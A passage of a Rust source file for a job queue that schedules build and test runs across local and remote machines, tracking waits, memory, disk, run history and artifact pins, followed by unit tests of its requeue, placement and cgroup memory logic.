            (Verdict::Infra, None) => "infra".to_string(),
        };
        let from_ended = |e: &runstav::methods::runners::CheckEnded| CheckState {
            check: e.check.clone(),
            done: true,
            stages: e
                .stages
                .iter()
                .map(|s| StageState {
                    stage: s.stage.clone(),
                    job: s.job.clone(),
                    state: state_of(s.verdict, None),
                    rc: Some(super::check::rc_text(s.verdict, None)),
                    log: s.log.clone(),
                })
                .collect(),
            ended: Some(e.clone()),
        };
        if let Some(e) = st.finished_checks.get(check) {
            return Some(from_ended(e));
        }
        if let Some(e) = st.check_ends.iter().find(|e| e.check == check) {
            return Some(from_ended(e));
        }
        let (rec, ends) = st.checks.open_checks().find(|(r, _)| r.check == check)?;
        let stages = rec
            .stages
            .iter()
            .map(|s| {
                if let Some(end) = ends.get(&s.job) {
                    let row = super::checks::stage_row(s, end);
                    return StageState {
                        stage: s.stage.clone(),
                        job: s.job.clone(),
                        state: state_of(row.verdict, Some(&end.verdict)),
                        rc: Some(super::check::rc_text(row.verdict, None)),
                        // an ended stage's log is readable while the check goes on (`--out` copies it at once)
                        log: row.log,
                    };
                }
                let state = match st.job(&s.job) {
                    Some(j) if j.phase.queued() => format!("queued: {}", waits(&j.phase)),
                    Some(j) => format!(
                        "running on {}",
                        j.phase
                            .site()
                            .map(|s| s.name().to_string())
                            .unwrap_or_default()
                    ),
                    // it ended and its end is on its way to the check
                    None => "ending".to_string(),
                };
                StageState {
                    stage: s.stage.clone(),
                    job: s.job.clone(),
                    state,
                    rc: None,
                    log: None,
                }
            })
            .collect();
        Some(CheckState {
            check: check.to_string(),
            done: false,
            stages,
            ended: None,
        })
    }

    /// Jobs waiting at least ten minutes that were not said yet, once each.
    pub fn wait_notices(&self, now: u64) -> Vec<super::checks::Notice> {
        let mut st = self.lock();
        let live = st.store.live();
        let waiting: Vec<(String, u64, String)> = live
            .iter()
            .filter(|j| j.phase.queued())
            .map(|j| (j.id.clone(), j.submitted, waits(&j.phase)))
            .collect();
        let mut out = st.checks.waited(&waiting, now);
        out.append(&mut st.stops);
        // the announcements: a wait's start, a change of its kind and every five minutes while it lasts; and the rows
        // of the wait history (`rq_wait`)
        let mut rows = vec![];
        for (id, _, text) in &waiting {
            let seen = st.waitlog.observe(id, text, now);
            rows.extend(seen.rows);
            if let Some(line) = seen.say {
                out.push(super::checks::Notice {
                    job: id.clone(),
                    text: line,
                });
            }
        }
        for gone in st.waitlog.open_jobs() {
            if !waiting.iter().any(|w| w.0 == gone) {
                rows.extend(st.waitlog.end(&gone, now));
            }
        }
        let live: Vec<String> = live.into_iter().map(|j| j.id).collect();
        st.waitlog.retain(&live);
        drop(st);
        if !rows.is_empty() {
            self.persist(Box::new(move |c| super::waits::save(c, &rows)));
        }
        out
    }

    /// What the queue knows now, as the resource graph's facts ([`super::graph`]): who runs where and reserves what,
    /// who waits on whom, the images the jobs use and the disk items each machine holds.
    fn graph_facts(st: &St) -> super::graph::Facts {
        use super::graph::{Facts, Kind, Running, WaitOn, Waiting};
        let mut by_machine: BTreeMap<String, Vec<(String, u64, Option<u64>)>> = BTreeMap::new();
        for (id, r) in &st.local_running {
            let until =
                (r.expected.minutes > 0.0).then(|| r.started + (r.expected.minutes * 60.0) as u64);
            by_machine.entry(LOCAL.to_string()).or_default().push((
                id.clone(),
                r.reserve_mib,
                until,
            ));
        }
        for (id, o) in &st.on {
            let until = (o.expected_s > 0.0).then(|| o.since + o.expected_s as u64);
            by_machine.entry(o.machine.clone()).or_default().push((
                id.clone(),
                o.reserve_mib,
                until,
            ));
        }
        let mut f = Facts::default();
        let live = st.store.live();
        let stage_of = |id: &str| {
            live.iter()
                .find(|j| j.id == id)
                .map(|j| j.spec.name.clone())
        };
        for (machine, jobs) in &mut by_machine {
            jobs.sort();
            for (i, (id, mib, until)) in jobs.iter().enumerate() {
                f.running.push(Running {
                    job: id.clone(),
                    stage: stage_of(id),
                    runner: machine.clone(),
                    slot: i as u32 + 1,
                    reserve_mib: *mib,
                    until: *until,
                });
            }
        }
        let biggest = by_machine
            .values()
            .flatten()
            .max_by_key(|(id, mib, _)| (*mib, id.clone()))
            .map(|(id, _, _)| id.clone());
        for j in live.iter().filter(|j| j.phase.queued()) {
            let text = waits(&j.phase);
            let on = match &j.phase {
                Phase::Held(Held::Needs(ids)) if !ids.is_empty() => WaitOn::Job(ids[0].clone()),
                Phase::Held(Held::StatePath { path, holder }) => WaitOn::Lease {
                    dir: path.display().to_string(),
                    holder: holder.clone(),
                },
                _ if text.contains("of memory") => match &biggest {
                    Some(h) => WaitOn::Memory { holder: h.clone() },
                    None => WaitOn::Resource(text.clone()),
                },
                _ => WaitOn::Resource(text.clone()),
            };
            f.waiting.push(Waiting {
                job: j.id.clone(),
                stage: Some(j.spec.name.clone()),
                on,
                reason: text,
            });
        }
        for j in &live {
            if let Some(img) = &j.place.image {
                f.uses.push((j.id.clone(), Kind::Image, img.clone()));
            }
            // what a job that started uses: its caches and artifacts, and the output folders it holds
            if !j.phase.queued() {
                let spec = &j.spec;
                for c in &spec.derived.caches {
                    f.uses.push((j.id.clone(), Kind::Cache, c.name.clone()));
                }
                for a in &spec.artifacts {
                    f.uses.push((j.id.clone(), Kind::Artifact, a.name.clone()));
                }
                for o in j.place.pack.iter().flat_map(|p| p.outputs.iter()) {
                    f.uses.push((j.id.clone(), Kind::Lease, o.clone()));
                }
            }
        }
        f.stored = st.graph_stored.clone();
        f.evicting = st.disk.open_orders();
        f
    }

    /// Looks at the graph now: every edge that appeared or went since the last look is one event, kept in memory and
    /// written to `graph_event` (migration 19); the events older than 14 days are dropped daily.
    pub fn graph_tick(&self, now: u64) {
        // the disk items are read every minute, the rest on every look
        let due = now.saturating_sub(self.lock().graph_disk_at) >= 60;
        let disks = due.then(|| self.disk_view(None, now));
        let mut st = self.lock();
        if let Some(disks) = disks {
            st.graph_stored = disks
                .iter()
                .flat_map(|d| {
                    d.items
                        .iter()
                        .map(move |(item, _)| (item.id.clone(), d.machine.clone()))
                })
                .collect();
            st.graph_disk_at = now;
        }
        let facts = Self::graph_facts(&st);
        let new = super::graph::build(&facts);
        let events = super::graph::diff(&st.graph, &new, now);
        st.graph = new;
        if events.is_empty() {
            return;
        }
        st.graph_events.extend(events.iter().cloned());
        let prune = now.saturating_sub(st.graph_pruned) >= 24 * 3600;
        if prune {
            st.graph_pruned = now;
            let cut = now.saturating_sub(super::graph::KEEP_S);
            st.graph_events.retain(|e| e.at >= cut);
        }
        drop(st);
        self.persist(Box::new(move |c| {
            super::graph::save(c, &events)?;
            if prune {
                super::graph::prune(c, now)?;
            }
            Ok(())
        }));
    }

    /// This machine's switches ([`LocalRunner`]): the ones given are set (`heavy_for_min` 0 and `max_job_mib` 0 clear
    /// theirs), then all three are returned as they stand at NOW. Nothing given only reads.
    pub fn switches(
        &self,
        battery_ok: Option<bool>,
        heavy_for_min: Option<u32>,
        max_job_mib: Option<u64>,
        now: u64,
    ) -> (bool, Option<u64>, Option<u64>) {
        if let Some(b) = battery_ok {
            self.local.set_battery_ok(b);
        }
        if let Some(m) = heavy_for_min {
            self.local
                .set_heavy_until((m > 0).then(|| now + u64::from(m) * 60));
        }
        if let Some(m) = max_job_mib {
            self.local.set_max_job_mib((m > 0).then_some(m));
        }
        let (b, until, ceiling) = self.local.switches();
        (b, until.filter(|u| *u > now), ceiling)
    }

    /// The graph now, or as it was at AT (replayed from the kept events).
    pub fn graph_at(&self, at: Option<u64>) -> super::graph::Graph {
        let st = self.lock();
        match at {
            None => st.graph.clone(),
            Some(t) => super::graph::at(&st.graph_events, t),
        }
    }

    /// The progress guard stopped job ID (WHY: `stuck (stall)`) and kept its report at REPORT: one hub notice says so
    /// (the shell's `__DRGNX_NOTIFY__` of slot-guard stops), taken with the wait notices ([`Queue::wait_notices`]).
    pub fn guard_stop(&self, id: &str, why: &str, report: &std::path::Path) {
        self.lock().stops.push(super::checks::Notice {
            job: id.to_string(),
            text: format!(
                "job {id} was stopped: {why}; the report is at {}",
                report.display()
            ),
        });
    }

    /// The progress guard's reading of local job ID (none: it is no longer under the guard): `jobs --once` shows it
    /// under the local machine.
    pub fn set_guard_line(&self, id: &str, line: Option<String>) {
        let mut st = self.lock();
        match line {
            Some(l) => st.guards.insert(id.to_string(), l),
            None => st.guards.remove(id),
        };
    }

    /// The wait history lines of job ID, for `jobs why`, and a note when it started on battery.
    pub fn wait_lines(&self, id: &str, now: u64) -> Vec<String> {
        let mut lines = self.lock().waitlog.lines(id, now);
        if self.local.ran_on_battery(id) {
            lines.push("ran on battery (battery_ok is set)".to_string());
        }
        lines
    }

    /// `jobs/why`: what job ID waits for, and what that waits for, to the end of the chain.
    pub fn why(&self, id: &str) -> Vec<runstav::methods::runners::WhyStep> {
        let st = self.lock();
        let view = |j: &str| -> Option<super::checks::JobView> {
            let q = st.job(j)?;
            let needs: Vec<String> = match &q.phase {
                Phase::Held(Held::Needs(ids)) => ids.clone(),
                _ => vec![],
            };
            let machine = q.phase.site().map(|s| s.name().to_string());
            let text = match (&machine, needs.first()) {
                (None, Some(n)) => format!("waits for job {n}"),
                (None, None) => waits(&q.phase),
                (Some(m), _) => format!("runs on {m}"),
            };
            let joined = q
                .place
                .pack
                .as_ref()
                .and_then(|p| st.checks.join(&p.identity, p.role))
                .filter(|l| l.id != q.id);
            let text = match joined {
                Some(l) => format!("{text} ({})", l.joined_line()),
                None => text,
            };
            // the waits it had before and has now (the history `rq_wait` keeps)
            let waits = st.waitlog.lines(j, crate::clock::wall_secs() as u64);
            let text = if waits.is_empty() {
                text
            } else {
                format!("{text} [{}]", waits.join("; "))
            };
            let eta_s = machine
                .as_deref()
                .map(|m| st.expected_on(&q.spec, m).minutes)
                .filter(|m| *m > 0.0)
                .map(|m| (m * 60.0) as u64);
            Some(super::checks::JobView { text, needs, eta_s })
        };
        super::checks::why(id, &view)
    }

    /// `jobs/status`'s machine block: each machine's memory, reservations, pressure, island and disk.
    pub fn machine_block(&self, now: u64) -> Vec<runstav::methods::runners::MachineLine> {
        use runstav::methods::runners::MachineLine;
        let disks = self.disk_view(None, now);
        let disk_of = |name: &str| -> Vec<(String, u64)> {
            disks
                .iter()
                .filter(|d| d.machine == name)
                .flat_map(|d| {
                    d.classes
                        .iter()
                        .map(|c| (c.kind.name().to_string(), c.bytes))
                })
                .collect()
        };
        // the filesystem's allocation, and the alarm when an io-heavy job would wait on it (Task 28)
        let notes_of = |name: &str| -> Vec<String> {
            let mut notes: Vec<String> = disks
                .iter()
                .filter(|d| d.machine == name)
                .filter_map(|d| d.btrfs_unallocated)
                .flat_map(|b| {
                    let gib = b as f64 / (1u64 << 30) as f64;
                    let mut v = vec![format!("btrfs: {gib:.1} GiB unallocated")];
                    if b < 4 << 30 {
                        v.push(
                            "ALARM: btrfs has under 4 GiB unallocated; io-heavy jobs wait for a balance"
                                .to_string(),
                        );
                    }
                    v
                })
                .collect();
            // the output pool: each output folder with its size and idle time
            for d in disks.iter().filter(|d| d.machine == name) {
                notes.extend(super::disk::pool_lines(d, now));
            }
            notes
        };
        let st = self.lock();
        let mut lines = vec![];
        let running: Vec<RunningJob> = st.local_running.values().cloned().collect();
        let reserved: u64 = running.iter().map(|r| r.reserve_mib).sum();
        let mut local = MachineLine {
            name: LOCAL.to_string(),
            free_mib: 0,
            reserved_mib: reserved,
            running: running.len() as u32,
            psi: None,
            island: None,
            disk: disk_of(LOCAL),
            notes: notes_of(LOCAL),
        };
        if let Some((m, _)) = self.local.state(&running, st.last_local_start, now) {
            local.free_mib = m.mem_available_mib;
            local.psi = Some((m.psi.mem_some10, m.psi.cpu_some10, m.psi.io_full10));
            local.island = m
                .island
                .as_ref()
                .and_then(|i| i.busy.as_ref().map(|j| j.0.clone()));
        }
        if let Some(level) = self.local.ladder_state(&running, st.last_local_start, now) {
            local
                .notes
                .push(super::local::ladder_text(level, running.len()));
        }
        if let Some(line) = self.local.degraded() {
            local.notes.push(line);
        }
        local.notes.extend(st.guards.values().cloned());
        lines.push(local);
        for (name, r) in &st.runners {
            let on: Vec<&OnMachine> = st.on.values().filter(|o| &o.machine == name).collect();
            lines.push(MachineLine {
                name: name.clone(),
                free_mib: r.ready.as_ref().map_or(0, |rd| rd.available_mib),
                reserved_mib: on.iter().map(|o| o.reserve_mib).sum(),
                running: on.len() as u32,
                psi: None,
                island: None,
                disk: disk_of(name),
                notes: notes_of(name),
            });
        }
        lines
    }

    /// `jobs/status`'s waiters: each queued job's place, oldest first, and what the head needs.
    pub fn waiter_lines(&self) -> Vec<runstav::methods::runners::WaiterLine> {
        let st = self.lock();
        let queued: Vec<QJob> = st
            .store
            .live()
            .into_iter()
            .filter(|j| j.phase.queued())
            .collect();
        let waiting: Vec<(String, u64)> =
            queued.iter().map(|j| (j.id.clone(), j.submitted)).collect();
        let head_need = super::waits::places(&waiting)
            .into_iter()
            .find(|(_, p, _)| *p == 1)
            .and_then(|(id, _, _)| {
                queued
                    .iter()
                    .find(|j| j.id == id)
                    .map(|j| j.spec.mem_mib.min)
            });
        super::waits::places(&waiting)
            .into_iter()
            .map(
                |(job, place, total)| runstav::methods::runners::WaiterLine {
                    job,
                    place: place as u32,
                    total: total as u32,
                    head_need_mib: head_need,
                },
            )
            .collect()
    }

    /// `jobs/history`: the runs of the job named NAME on each machine: how many, how long, the p95 of its memory.
    pub fn history_by_name(&self, name: &str) -> Vec<runstav::methods::runners::HistoryLine> {
        let st = self.lock();
        let mut by_machine: BTreeMap<String, Vec<&HistRow>> = BTreeMap::new();
        for (key, machines) in &st.history {
            let mut parts = key.split('\u{1f}');
            let named = parts.nth(2) == Some(name) && key.contains("suite");
            if !named {
                continue;
            }
            for (m, rows) in machines {
                by_machine.entry(m.clone()).or_default().extend(rows.iter());
            }
        }
        by_machine
            .into_iter()
            .map(|(machine, rows)| {
                let runs = rows.len() as u32;
                let minutes =
                    rows.iter().map(|r| r.wall_s).sum::<f64>() / f64::from(runs.max(1)) / 60.0;
                let mut peaks: Vec<u64> = rows.iter().map(|r| r.mem_peak_mib).collect();
                peaks.sort_unstable();
                let p95 = (!peaks.is_empty()).then(|| {
                    peaks[((peaks.len() as f64 * 0.95).ceil() as usize).clamp(1, peaks.len()) - 1]
                });
                runstav::methods::runners::HistoryLine {
                    machine,
                    runs,
                    minutes,
                    mem_p95_mib: p95,
                }
            })
            .collect()
    }

    /// `jobs/artifacts`: the artifacts the queue knows, of KIND when given.
    pub fn artifact_lines(
        &self,
        kind: Option<&str>,
    ) -> Vec<runstav::methods::runners::ArtifactLine> {
        let st = self.lock();
        st.artifacts
            .rows()
            .filter(|r| kind.is_none_or(|k| r.kind == k))
            .map(|r| runstav::methods::runners::ArtifactLine {
                key: r.key.0.clone(),
                kind: r.kind.clone(),
                name: r.use_.clone(),
                bytes: r.size,
                holder: r.runner.clone().unwrap_or_default(),
                last_use: r.last_used,
                pinned: !r.pins.is_empty(),
            })
            .collect()
    }

    /// `jobs pin add|rm ID`: the user's pin on the artifacts whose key starts with ID (at least 6 digits), kept through the
    /// disk guard. False: no artifact has that key (the caller tries the disk's items).
    pub fn pin_artifact(&self, id: &str, on: bool) -> villa::Result<bool> {
        if id.len() < 6 || !id.chars().all(|c| c.is_ascii_hexdigit()) {
            return Ok(false);
        }
        let mut st = self.lock();
        let keys: BTreeSet<forseti::ArtifactKey> = st
            .artifacts
            .rows()
            .filter(|r| r.key.0.starts_with(id))
            .map(|r| r.key.clone())
            .collect();
        if keys.len() > 1 {
            return Err(villa::Error::invalid(format!(
                "{id} starts {} artifact keys: give more digits",
                keys.len()
            )));
        }
        let Some(key) = keys.into_iter().next() else {
            return Ok(false);
        };
        if on {
            st.artifacts.pin(&key, USER_PIN);
        } else {
            st.artifacts.unpin(&key, USER_PIN);
        }
        self.flush_artifacts(&mut st);
        Ok(true)
    }

    /// The user's pins now: artifact keys.
    pub fn pins(&self) -> Vec<String> {
        let st = self.lock();
        st.artifacts
            .rows()
            .filter(|r| r.pins.contains(USER_PIN))
            .map(|r| r.key.0.clone())
            .collect()
    }

    /// `jobs retire`: the queue lets go of what the retired worktrees held (a task's pins on its evidence, named by the
    /// worktree's path); how many pins went.
    pub fn retire(&self, paths: &[String]) -> u32 {
        let mut st = self.lock();
        let n = st.artifacts.unpin_where(|why| {
            paths
                .iter()
                .any(|p| why == p || why.starts_with(&format!("{p}/")))
        });
        self.flush_artifacts(&mut st);
        n
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    // [D] pure: a row-selected rerun of one nextest row, named as the junit parser names it (`classname::name`), selects
    // exactly that row by the group the parser reported (the binary id, which may hold `::` or `/`), never by splitting
    // the name: a lib row, an integration binary's row and a bin row
    #[test]
    fn a_junit_row_reruns_by_its_reported_class_and_test() {
        let mut spec = blank_spec("x1");
        spec.command = vec!["run".into(), ROWS.into()];
        let template = "args:--filterset=binary_id(={class}) & test(={test})";
        let rows = [
            ("mycrate::tests::bad", "mycrate", "tests::bad"),
            ("mycrate::it::foo", "mycrate::it", "foo"),
            (
                "mycrate::bin/mycrate::tests::good",
                "mycrate::bin/mycrate",
                "tests::good",
            ),
        ];
        for (row, class, test) in rows {
            let suite = Suite {
                parser: "junit".into(),
                dialect: Some(template.into()),
                listed: vec![row.into()],
                classes: [(row.to_string(), class.to_string())].into(),
            };
            assert_eq!(
                attempt_spec(&spec, Some(&suite), None).command,
                [
                    "run".to_string(),
                    format!("--filterset=binary_id(={class}) & test(={test})")
                ],
                "{row}"
            );
        }
        // a row of another parser has no class: `{test}` is the whole name
        let tap = Suite {
            parser: "tap".into(),
            dialect: Some(template.into()),
            listed: vec!["mycrate::it::foo".into()],
            classes: Default::default(),
        };
        assert_eq!(
            attempt_spec(&spec, Some(&tap), None).command,
            ["run", "--filterset=binary_id(=) & test(=mycrate::it::foo)"]
        );
    }

    // [D] pure: a first attempt runs every listed row; a requeue only those without a result
    #[test]
    fn a_requeue_runs_only_the_rows_without_a_result() {
        let mut spec = blank_spec("x1");
        spec.command = vec!["run".into(), ROWS.into()];
        let listed: Vec<String> = (1..=5).map(|i| format!("t{i}")).collect();
        let suite = Suite {
            parser: "junit".into(),
            dialect: Some("args:{name}".into()),
            listed: listed.clone(),
            classes: Default::default(),
        };
        let first = attempt_spec(&spec, Some(&suite), None);
        assert_eq!(first.command, ["run", "t1", "t2", "t3", "t4", "t5"]);
        assert_eq!(first.select.as_deref(), Some("t1 t2 t3 t4 t5"));
        let mut rows = Rows::default();
        rows.record(1, "t1", "pass", "desktop");
        rows.record(1, "t3", "fail", "desktop");
        let second = attempt_spec(&spec, Some(&suite), Some(&rows));
        assert_eq!(second.command, ["run", "t2", "t4", "t5"]);
        assert_eq!(second.select.as_deref(), Some("t2 t4 t5"));
        // the whole job again, as it is: no place for the selector (a placeholder inside an item is no place), a parser
        // that reads no rows, no dialect, or no suite
        let mut no_place = spec.clone();
        no_place.command[1] = format!("all-{ROWS}");
        let exit = Suite {
            parser: "exit".into(),
            dialect: Some("args:{name}".into()),
            listed: listed.clone(),
            classes: Default::default(),
        };
        let no_dialect = Suite {
            dialect: None,
            ..suite.clone()
        };
        for (s, su) in [
            (&no_place, Some(&suite)),
            (&spec, Some(&exit)),
            (&spec, Some(&no_dialect)),
            (&spec, None),
        ] {
            assert!(!selects_rows(s, su));
            assert_eq!(attempt_spec(s, su, Some(&rows)), *s);
        }
        assert!(selects_rows(&spec, Some(&suite)));
    }

    // [D] pure (a runner's link fed by hand): attempt 1 is lost after every row is in the hub's copy of its log; the
    // job ends from those rows, judged as a finish is, and nothing runs again
    #[test]
    fn a_requeue_with_every_row_done_finishes_from_the_rows() {
        saman::block_on_current(async move {
            use super::super::transport::{Channel, Channels};
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = Queue::new(QueueCfg {
                hub_id: "h".into(),
                exec_root: dir.path().to_path_buf(),
                local: LocalRunner::new(super::super::local::Admission::Fixed(1), dir.path()),
                db: None,
                store: dir.path().join("runtime.db"),
            });
            q.adopt("xbusy", Priority::P1, 100);
            let idle = || Channel::new(Box::new(tokio::io::sink()), Box::new(tokio::io::empty()));
            let session = Session::start(
                "r1",
                Channels {
                    control: idle(),
                    bulk_in: idle(),
                    bulk_out: idle(),
                },
                q.route(),
                q.link_events(),
            );
            q.add_runner(
                RemoteRunner {
                    os: Default::default(),
                    arch: "x86_64".into(),
                    name: "r1".into(),
                    trust: RunnerTrust::Mine,
                    accept: Accept::All,
                    grace_s: 0,
                    image: None,
                },
                session,
            );
            let hello = Frame::HelloOk {
                version: PROTO_VERSION,
                bundle: String::new(),
                hub_id: "h".into(),
                runner_id: String::new(),
                boot_id: String::new(),
                linger: false,
                attempts: vec![],
                missing: vec![],
            };
            q.on_link(
                LinkEvent::Frame {
                    runner: "r1".into(),
                    frame: hello,
                },
                100,
            );
            let listed: Vec<String> = ["t1", "t2", "t3"].map(String::from).to_vec();
            let mut spec = blank_spec("x1");
            spec.command = vec!["run".into(), ROWS.into()];
            q.submit(
                Submit {
                    id: "x1".into(),
                    session: Some("s1".into()),
                    own: Priority::P3,
                    spec,
                    place: Placement {
                        heavy: true,
                        suite: Some(Suite {
                            parser: "tap".into(),
                            dialect: Some("args:{name}".into()),
                            listed,
                            classes: Default::default(),
                        }),
                        ..Placement::default()
                    },
                    pending: Value::Null,
                    inputs: None,
                },
                100,
            );
            q.tick(100);
            assert_eq!(q.row("x1").and_then(|r| r.machine), Some("r1".into()));
            // every listed row reached the hub's copy before the link was lost
            std::fs::create_dir_all(dir.path().join("x1")).unwrap();
            let rows = "ok 1 - t1\nok 2 - t2 # SKIP\nok 3 - t3\n";
            crate::fsio::write(dir.path().join("x1/log"), rows).unwrap();
            let out = q.on_link(
                LinkEvent::Lost {
                    runner: "r1".into(),
                    why: "test".into(),
                },
                110,
            );
            let [
                Outcome::Done {
                    id,
                    attempt: 1,
                    result,
                    shared: None,
                    ..
                },
            ] = &out[..]
            else {
                panic!("the job didn't end from its rows: {out:?}");
            };
            assert_eq!(id, "x1");
            assert_eq!(result["verdict"], "Pass", "{result}");
            assert_eq!(
                result["counts"],
                json!({"ran": 2, "passed": 2, "failed": 0, "skipped": 1, "crashed": 0})
            );
            assert_eq!(q.row("x1"), None, "the job left the queue");
            assert!(q.tick(120).starts.is_empty());
        })
    }

    // [D] pure (runtime.db in a folder): what placement learned comes back after a hub restart; with no history,
    // nothing is learned and placement is the static rule's
    #[test]
    fn learned_placement_comes_back_after_a_restart() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (_store, db) = crate::runtime_db::open(dir.path()).unwrap();
            let queue = |db: Option<urdr::Handle>| {
                Queue::new(QueueCfg {
                    hub_id: "h".into(),
                    exec_root: dir.path().to_path_buf(),
                    local: LocalRunner::new(super::super::local::Admission::Fixed(1), dir.path()),
                    db,
                    store: dir.path().join("runtime.db"),
                })
                .0
            };
            let fresh = queue(None);
            fresh.restore_kept(kept(&db).await);
            assert_eq!(fresh.lock().learned, Learned::default());
            assert!(fresh.lock().history.is_empty());
            let mut spec = blank_spec("x1");
            spec.command = vec!["make".into(), "check".into()];
            let ran = |verdict: &str, wall: f64, disturbed: bool| json!({"verdict": verdict, "wall_s": wall, "cpu_s": wall, "mem_peak_mib": 100, "io_mib": 1200, "disturbed": disturbed});
            let q = queue(Some(db.clone()));
            {
                let mut st = q.lock();
                q.record_run(&mut st, &spec, "desktop", &ran("Pass", 600.0, false), 10);
                q.record_run(&mut st, &spec, "laptop", &ran("Red", 900.0, false), 20);
                // a disturbed run and a timeout teach nothing
                q.record_run(&mut st, &spec, "laptop", &ran("Pass", 9000.0, true), 30);
                q.record_run(&mut st, &spec, "laptop", &ran("Timeout", 9000.0, false), 40);
            }
            q.flush().await;
            let live = q.lock().learned.clone();
            assert_eq!(live.ratio("laptop", "desktop"), Some(1.5));
            let again = queue(None);
            again.restore_kept(kept(&db).await);
            let st = again.lock();
            assert_eq!(st.learned, live);
            assert_eq!(st.history_of(&forseti::history_key(&spec)).len(), 2);
            assert!(
                st.history_of(&forseti::history_key(&spec))
                    .iter()
                    .all(|r| r.io_mib == 1200),
                "the IO a job read and wrote survives a restart"
            );
        })
    }

    // [D] pure (Task 10b): what a result says its cgroup read and wrote becomes the job's expected IO, per runner
    #[test]
    fn an_offer_carries_the_jobs_expected_io() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        let spec = blank_spec("x1");
        let ran = |io: u64| json!({"verdict": "Pass", "wall_s": 60.0, "cpu_s": 60.0, "mem_peak_mib": 100, "io_mib": io});
        let mut st = q.lock();
        assert_eq!(st.expected_on(&spec, "r1").io_p95_mbps, None);
        q.record_run(&mut st, &spec, "r1", &ran(1200), 10);
        assert_eq!(st.expected_on(&spec, "r1").io_p95_mbps, Some(20.0));
    }

    // [D] pure (design §0.3 R6): admission reads the job's history. A runner's offer carries what the job's runs there
    // expect (else its runs elsewhere); a job with no runs anywhere is offered with nothing known.
    #[test]
    fn an_offer_carries_the_jobs_history_on_that_runner() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        let spec = blank_spec("x1");
        let ran = |peak: u64| json!({"verdict": "Pass", "wall_s": 60.0, "cpu_s": 60.0, "mem_peak_mib": peak});
        let mut st = q.lock();
        assert_eq!(st.expected_on(&spec, "r1").mem_p95_mib, None);
        q.record_run(&mut st, &spec, "r1", &ran(600), 10);
        q.record_run(&mut st, &spec, "r1", &ran(600), 20);
        q.record_run(&mut st, &spec, "r2", &ran(3000), 30);
        assert_eq!(st.expected_on(&spec, "r1").mem_p95_mib, Some(600));
        assert_eq!(st.expected_on(&spec, "r2").mem_p95_mib, Some(3000));
        assert!(st.expected_on(&spec, "r3").known(), "runs elsewhere count");
        assert!(forseti::admit::small(&st.expected_on(&spec, "r1")));
        assert!(!forseti::admit::small(&st.expected_on(&spec, "r2")));
    }

    // [D] pure (design §5.7): the time box a runner is offered is the pack's, capped at three times the job's p95 wall
    // time there (else elsewhere's); a job with no runs keeps the pack's
    #[test]
    fn an_offer_caps_the_time_box_at_three_p95() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        let mut spec = blank_spec("x1");
        spec.timeout_s = 3600;
        let ran = |wall: f64| json!({"verdict": "Pass", "wall_s": wall, "cpu_s": 1.0, "mem_peak_mib": 100});
        let mut st = q.lock();
        assert_eq!(st.timeout_on(&spec, "r1"), 3600);
        q.record_run(&mut st, &spec, "r1", &ran(300.0), 10);
        q.record_run(&mut st, &spec, "r1", &ran(400.0), 20);
        assert_eq!(st.timeout_on(&spec, "r1"), 1200);
        // a long job keeps the pack's maximum
        q.record_run(&mut st, &spec, "r1", &ran(3000.0), 30);
        assert_eq!(st.timeout_on(&spec, "r1"), 3600);
        // elsewhere's runs count on a runner with none
        assert!(st.timeout_on(&spec, "r9") <= 3600);
    }

    // [D] pure (a cgroup tree in a folder, as `slices.rs`'s rows): a job here counts what its slice uses (design §0.3
    // R2, C1): `memory.current` 3 GiB less 0.5 GiB of page cache is 2,560 MiB, read at each tick
    #[cfg(target_os = "linux")]
    #[test]
    fn a_local_job_counts_what_its_slice_uses() {
        let dir = tempfile::tempdir().unwrap();
        let manager = dir.path().join("cg");
        let slice = crate::exec::unit::job_slice_name("x1");
        let at = manager.join(sleipnir::linux::probe::slice_path(&slice));
        std::fs::create_dir_all(&at).unwrap();
        crate::fsio::write(at.join("memory.current"), format!("{}\n", 3u64 << 30)).unwrap();
        crate::fsio::write(
            at.join("memory.stat"),
            format!("anon 1\nfile {}\n", 512u64 << 20),
        )
        .unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        q.read_local_use(Box::new(move |id| {
            super::super::local::slice_used_mib(&manager, &crate::exec::unit::job_slice_name(id))
        }));
        q.submit(job("x1", Priority::P3, 4096), 100);
        assert_eq!(q.tick(100).starts, vec!["x1".to_string()]);
        q.tick(101);
        assert_eq!(q.lock().local_running["x1"].current_mib, 2560);
    }

    // [D] pure: a slice that can't be read counts the job's whole reservation as used, and the queue says so once
    #[test]
    fn an_unreadable_slice_counts_its_reserve_and_says_so_once() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        q.read_local_use(Box::new(|_| None));
        q.submit(job("x1", Priority::P3, 4096), 100);
        q.tick(100);
        q.tick(101);
        q.tick(102);
        let st = q.lock();
        let rj = &st.local_running["x1"];
        assert_eq!(rj.current_mib, rj.reserve_mib);
        assert_eq!(st.unread_said, 1, "said once, not per tick");
    }

    /// Job ID (see [`job`]) that needs the jobs NEEDS.
    fn needing(id: &str, own: Priority, needs: &[&str]) -> Submit {
        let mut s = job(id, own, 64);
        s.spec.needs = needs.iter().map(|n| JobId((*n).into())).collect();
        s
    }

    // [D] pure (design §5.6, `forseti::drain_may_start`): a whole-machine timing run waits while P1–P2 work is
    // pending; then its machine drains (no new work starts there), it starts once the machine is empty, and the
    // machine stays its own until it ends
    #[test]
    fn whole_machine_drains_and_waits_for_p1_p2() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = Queue::new(QueueCfg {
            hub_id: "h".into(),
            exec_root: dir.path().to_path_buf(),
            local: LocalRunner::new(super::super::local::Admission::Fixed(4), dir.path()),
            db: None,
            store: dir.path().join("runtime.db"),
        });
        let ran = |q: &Queue, id: &str, at: u64| {
            q.ran_here(id, &json!({"verdict": "Pass", "wall_s": 5.0}), at);
            q.release(id);
        };
        q.submit(job("w1", Priority::P3, 64), 100);
        assert_eq!(q.tick(100).starts, vec!["w1".to_string()]);
        let mut t = job("t", Priority::P3, 64);
        t.spec.lane = forseti::Lane::Timing { pinned: None };
        t.place.machine = Machine::Local;
        q.submit(t, 101);
        q.submit(job("p2", Priority::P2, 64), 101);
